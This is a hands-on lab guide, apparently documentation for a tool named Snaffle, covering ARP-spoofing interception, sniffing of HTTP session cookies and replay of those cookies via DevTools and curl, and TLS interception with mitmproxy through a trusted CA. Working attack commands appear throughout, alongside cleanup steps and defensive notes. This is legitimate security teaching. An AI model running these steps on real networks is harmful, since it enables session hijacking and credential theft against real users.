# Session interception and hijacking labs

These exercises demonstrate three different security boundaries. Use accounts and applications you own on an isolated host-only network.

The key distinction is:

- A **TLS session ID** is TLS metadata. It is not an account credential.
- An **application session credential** is usually an HTTP cookie or authorization token. Replaying it may reproduce authenticated application state.

Snaffle does not automatically log into accounts. It captures and reports candidate credentials; you verify replay behavior in a separate browser.

## Topology

The examples use the existing host-only lab subnet:

| Machine | Address | Role |
|---|---|---|
| Victim VM | `192.168.56.20` | Uses a browser and an account you own |
| Kali VM | `192.168.56.10` | Runs Snaffle and, in Lab 3, mitmproxy |
| Application VM | `192.168.56.30` | Hosts your application |
| Application gateway | `192.168.56.1` | Used only when the application is reached through a gateway |

Use `eth0` as the example Kali interface; replace it with the actual interface. For an application on `192.168.56.30`, poison victim `192.168.56.20` and server `192.168.56.30`. For an application reached through a gateway, poison the victim and that gateway instead.

Build Snaffle on Kali:

```bash
go build -o snaffle ./cmd/snaffle
```

Use a disposable browser profile on the victim, especially for Lab 3.

---

## Lab 1 — Passive HTTPS interception

This demonstrates what an ARP-positioned attacker can observe **without endpoint keys, a trusted attacker CA, or a TLS vulnerability**.

### 1. Start the collector on Kali

```bash
./snaffle collect -l 127.0.0.1:4444 -o loot/passive-https
```

### 2. Enable forwarding

Record and then set the current value:

```bash
sysctl -n net.ipv4.ip_forward | sudo tee /tmp/snaffle-old-ip-forward
sudo sysctl -w net.ipv4.ip_forward=1
```

### 3. Start capture

For an application on `192.168.56.30`:

```bash
sudo ./snaffle sniff \
  -i eth0 \
  -a 127.0.0.1:4444 \
  -f 'host 192.168.56.20 and host 192.168.56.30'
```

### 4. Start ARP interception in another Kali terminal

```bash
sudo ./snaffle arp \
  -i eth0 \
  -t 192.168.56.20 \
  -g 192.168.56.30 \
  -p 2s
```

Use the actual gateway address instead of `192.168.56.30` if the server is reached through a gateway.

### 5. Log in on the victim

Use the application normally over HTTPS. Expected Snaffle output resembles:

```text
[TLS] 192.168.56.20:51514 -> 192.168.56.30:443 | ClientHello SNI: app.lab
[TLS] 192.168.56.20:51514 -> 192.168.56.30:443 | ClientHello Session ID: ...
```

Depending on the connection, the ClientHello may have SNI but no session ID. TLS 1.3 legacy session IDs are not necessarily resumption identifiers.

### Expected result

You should see connection metadata but **no decrypted HTTP account requests and no application cookie from inside HTTPS**. That is a successful demonstration of TLS protection, not a Snaffle failure.

Stop ARP with **Ctrl-C**, stop capture and the collector, restore forwarding after the labs, and retain the PCAP for comparison with Lab 3.

---

## Lab 2 — HTTP application-cookie hijacking

This demonstrates the complete attack when application traffic is already plaintext. Use an HTTP application you own with two test accounts, or use one account and a logged-out attacker browser.

### 1. Start interception

Run the collector and enable forwarding as in Lab 1, using a different output directory:

```bash
./snaffle collect -l 127.0.0.1:4444 -o loot/http-session
```

Capture HTTP traffic:

```bash
sudo ./snaffle sniff \
  -i eth0 \
  -a 127.0.0.1:4444 \
  -f 'host 192.168.56.20 and host 192.168.56.30 and tcp port 8080'
```

Start ARP interception with the same victim/server addresses.

### 2. Log in on the victim

Open the application over **HTTP**, for example:

```text
http://192.168.56.30:8080/
```

Log in and navigate to an account-only page. The application should issue a session cookie such as `session`, `PHPSESSID`, or `JSESSIONID`.

### 3. Find the candidate credential on Kali

Snaffle emits dedicated events for `Cookie`, `Set-Cookie`, and `Authorization` headers:

```text
[session] 192.168.56.20:51514 -> 192.168.56.30:8080 |
heuristic: candidate session credential (replay not verified): Cookie: session=abc123...
```

Generic HTTP header events and the PCAP provide a second way to inspect the request.

### 4. Log into the attacker account

In a separate browser or profile on Kali, open the same application and log into a different account you own. Confirm that the displayed identity is the attacker identity.

This gives you an existing application cookie to replace. A logged-out browser also works for applications that accept a new cookie value directly.

### 5. Replace the cookie in browser DevTools

Do not use `document.cookie`; `HttpOnly` cookies are intentionally unavailable to JavaScript.

Firefox:

1. Open **Settings → More tools → Web Developer Tools**.
2. Open **Storage → Cookies**.
3. Select the application origin.
4. Find the existing session cookie.
5. Keep its name, domain, path, and flags unchanged.
6. Replace only its value with the victim value from Snaffle.

Chrome/Chromium:

1. Open **DevTools → Application → Storage → Cookies**.
2. Select the application origin.
3. Replace the existing session cookie's value with the victim value.

Refresh the account page or navigate to it again. If the application accepts the session, the response now displays the victim identity. This is the completed application-session hijack.

### 6. Verify with curl instead of a browser

For a cookie named `session`:

```bash
curl -i \
  -H 'Cookie: session=VICTIM_VALUE' \
  'http://192.168.56.30:8080/account'
```

Use the application's actual cookie name and account path.

### Why this works

The server receives the same application session identifier it issued to the victim. Unless the application adds binding, rotation, expiration, or another check, it cannot distinguish this replay from the victim's next request.

An `Authorization: Bearer ...` header is another candidate credential, but its replay mechanism is an HTTP header rather than a browser cookie. Applications using tokens stored only in browser local storage must transmit the token in a request before a passive observer can see it.

---

## Lab 3 — TLS-terminating interception with a trusted lab CA

This models an attacker-controlled trusted CA or enterprise TLS inspection. It does **not** model an unaided passive attacker.

Snaffle remains the packet collector. `mitmproxy` terminates TLS and exposes decrypted HTTP. A separate proxy is necessary because Snaffle does not terminate application TLS.

### 1. Install and initialize mitmproxy on Kali

```bash
sudo apt-get update
sudo apt-get install -y mitmproxy iptables
mitmproxy --listen-port 8081
```

Stop that first proxy with **Ctrl-C**. Its CA should now exist at:

```text
~/.mitmproxy/mitmproxy-ca-cert.pem
```

### 2. Trust the CA only in the disposable victim browser profile

Copy `mitmproxy-ca-cert.pem` to the victim using a shared folder or another lab-only method. Import it in the disposable browser's certificate manager as a CA trusted for websites.

Do not reuse an everyday browser profile, and remove this CA after the exercise. Trusting this CA allows anyone holding its corresponding private key to issue certificates the browser accepts.

### 3. Redirect forwarded HTTP and HTTPS to mitmproxy

Save the current firewall state if needed. Then add PREROUTING redirects on Kali:

```bash
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-ports 8080
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-ports 8080
```

Start the transparent proxy:

```bash
mitmproxy --mode transparent --listen-host 0.0.0.0 --listen-port 8080 --showhost
```

Leave it running.

### 4. Start ARP interception

In another Kali terminal, enable forwarding and start Snaffle ARP interception as in Lab 1. Snaffle capture is optional here; mitmproxy is the component that reveals decrypted HTTP.

### 5. Log in on the victim

Visit your HTTPS application. Because the victim trusts the mitmproxy CA, the browser should accept the proxy-generated certificate without a warning.

In mitmproxy, inspect account requests and response headers. Look for:

```text
Cookie: session=...
Set-Cookie: session=...
Authorization: Bearer ...
```

Use mitmproxy's flow search and request-detail views to inspect the complete request.

### 6. Replay the application credential

Repeat the browser-cookie replacement procedure from Lab 2, or send the cookie/header with curl. Verify whether the application displays the victim identity.

### Expected comparison

| Scenario | TLS session metadata | Decrypted HTTP | Application-cookie replay possible |
|---|---|---|---|
| Lab 1: passive HTTPS | Yes | No | Not from captured HTTP because none is visible |
| Lab 2: plain HTTP | Not applicable | Yes | Yes, if the application accepts replay |
| Lab 3: trusted-CA TLS proxy | Yes | Yes, in mitmproxy | Yes, if the application accepts replay |

---

## Cleanup

Stop ARP interception with **Ctrl-C** and wait for its restoration-attempt message. Verify both hosts with `ip neigh`.

Remove Lab 3 firewall redirects:

```bash
sudo iptables -t nat -D PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-ports 8080
sudo iptables -t nat -D PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-ports 8080
```

Restore forwarding:

```bash
sudo sysctl -w "net.ipv4.ip_forward=$(cat /tmp/snaffle-old-ip-forward)"
```

Stop mitmproxy, capture, and collector. Remove the mitmproxy CA from the disposable victim browser, then delete that browser profile and any saved TLS keys, cookies, flows, and PCAPs you no longer need.

## Limitations to record in a report

- Session-cookie presence does not prove replay succeeds.
- Applications can rotate, expire, revoke, or bind sessions.
- MFA protects login but does not automatically prevent replay of an already authenticated token.
- HSTS and correct certificate validation help prevent downgrade and untrusted-proxy attacks.
- `Secure`, `HttpOnly`, and `SameSite` cookies address different risks; none makes plaintext network transport safe.
- A real production application reached outside the isolated network is no longer a contained VM lab.
